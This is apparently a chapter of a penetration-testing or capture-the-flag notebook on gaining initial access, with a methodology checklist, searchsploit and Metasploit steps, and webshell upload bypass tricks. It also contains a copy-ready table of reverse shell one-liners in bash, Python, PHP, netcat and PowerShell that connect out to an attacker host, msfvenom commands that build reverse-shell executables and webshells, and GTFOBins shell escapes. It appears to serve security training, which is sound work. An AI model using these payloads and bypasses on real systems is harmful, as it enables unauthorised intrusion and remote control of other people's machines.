# 02 · Foothold (Initial Access)

> Phase goal: Turn a recon finding into a working shell or authenticated access.
> Confirm the vulnerability manually before firing an automated exploit.

---

## Methodology

```
1. Build a hypothesis from recon: which service/version/finding is the way in?
2. Search for public exploits matching that exact version
3. Read the exploit before running it — know what it does and what it needs
4. Try default/known creds before brute-forcing anything
5. Prefer the quietest working method (manual > scripted > Metasploit)
6. Get a shell → stabilise it immediately (see 00 · Pre-Engagement)
7. Capture user.txt / proof of access, document the vector
```

---

## Searching for Public Exploits

```bash
searchsploit <service> <version>
searchsploit -m <EDB-ID>                 # copy exploit to current dir
searchsploit -x <EDB-ID>                 # view exploit source first

# Web
site:exploit-db.com <service> <version>
```

Read every exploit's source before running it — many require editing a target IP/port inline, and some are destructive (DoS) rather than RCE.

## Metasploit

```bash
msfconsole -q
search <service> <version>
use exploit/<path>
set RHOSTS $TARGET
set LHOST $HOST
options                  # check every required option before running
run
```

## Web Application Foothold

Cross-reference with [07 · Web Attacks](07-web-attacks.md) for the exploitation techniques themselves — this is the "turn it into a shell" checklist:

```
1. Known CMS/framework + version → searchsploit for an auth bypass or RCE
2. File upload available → try unrestricted upload → webshell (see 07, upload bypass list)
3. Admin panel found → try default creds (see 08 · Password Attacks)
4. LFI confirmed → escalate via log/session poisoning, php://filter chains, or PHP wrappers
5. Command injection confirmed → upgrade one-liner RCE to a full reverse shell
```

### Webshell upload checklist (once upload is possible)

1. Try the raw malicious extension first (`.php`, `.phtml`, `.jsp`) — don't assume filtering exists.
2. Swap `Content-Type` to `image/jpeg` while uploading `.php`.
3. Double extension: `shell.php.jpg`.
4. Alternate extensions the server still executes: `.phtml`, `.php5`, `.pht`.
5. Prepend magic bytes (`\xFF\xD8\xFF`) to the shell so content-sniffing passes.
6. Drop a `.htaccess` (`AddType application/x-httpd-php .jpg`) in a writable upload dir to make `.jpg` execute as PHP.
7. Confirm the upload path is directly browsable/executable — a successful upload doesn't always mean RCE.

## Default / Known Credential Checks

Try these against every exposed service before reaching for Hydra — see the full table in [08 · Password Attacks](08-password-attacks.md).

```bash
# SSH/FTP/SMB with blank or username-as-password
ssh <user>@$TARGET            # try <user>:<user>
smbclient -L //$TARGET -U '<user>%<user>'
```

## Reverse Shell Catchers

```bash
rlwrap nc -lvnp $LPORT
msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD linux/x64/shell_reverse_tcp; set LHOST '"$HOST"'; set LPORT '"$LPORT"'; run'
```

**Common errors:** connection never arrives → check `$HOST` is the IP on the VPN/tun interface reachable from target, not a local-only interface; and that nothing else already owns `$LPORT` (`ss -tlnp | grep $LPORT`).

## Reverse Shell Payloads

| Lang/Tool | Payload |
| --- | --- |
| Bash TCP | `bash -i >& /dev/tcp/$HOST/$LPORT 0>&1` |
| Python3 | `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash"])'` |
| PHP | `php -r '$sock=fsockopen("ATTACKER",PORT);exec("/bin/bash -i <&3 >&3 2>&3");'` |
| Netcat (OpenBSD, no `-e`) | `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f\|/bin/bash -i 2>&1\|nc ATTACKER PORT >/tmp/f` |
| Windows (PowerShell) | `powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('ATTACKER',PORT);$s=$c.GetStream();[byte[]]$b=0..65535\|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 \| Out-String );$sb2=$sb+'PS '+(pwd).Path+'> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()}"` |

Full generator + more languages: [revshells.com](https://www.revshells.com)

## MSFvenom Payloads

| Type | Command |
| --- | --- |
| Linux ELF | `msfvenom -p linux/x64/shell_reverse_tcp LHOST=$HOST LPORT=$LPORT -f elf -o shell` |
| Windows EXE | `msfvenom -p windows/x64/shell_reverse_tcp LHOST=$HOST LPORT=$LPORT -f exe -o shell.exe` |
| PHP webshell | `msfvenom -p php/reverse_php LHOST=$HOST LPORT=$LPORT -f raw -o shell.php` |
| ASP.NET | `msfvenom -p windows/x64/shell_reverse_tcp LHOST=$HOST LPORT=$LPORT -f aspx -o shell.aspx` |
| WAR (Tomcat) | `msfvenom -p java/jsp_shell_reverse_tcp LHOST=$HOST LPORT=$LPORT -f war -o shell.war` |

## GTFOBins / LOLBAS Quick Index

Useful the moment a foothold gives restricted command execution (e.g. a limited webshell or a SUID binary found pre-shell):

| Binary | Shell escape |
| --- | --- |
| find | `find . -exec /bin/sh \; -quit` |
| vim | `vim -c ':!/bin/sh'` |
| python/python3 | `python -c 'import os; os.system("/bin/sh")'` |
| awk | `awk 'BEGIN {system("/bin/sh")}'` |

---

## Checklist — Foothold Complete?

- [ ] Hypothesis written down before touching exploits
- [ ] Exploit source reviewed before running
- [ ] Default creds tried before any brute force
- [ ] Shell obtained and immediately stabilised
- [ ] Vector documented (what, why it worked)
- [ ] user.txt / initial proof captured

---

*[← Back to Index](./README.md)*
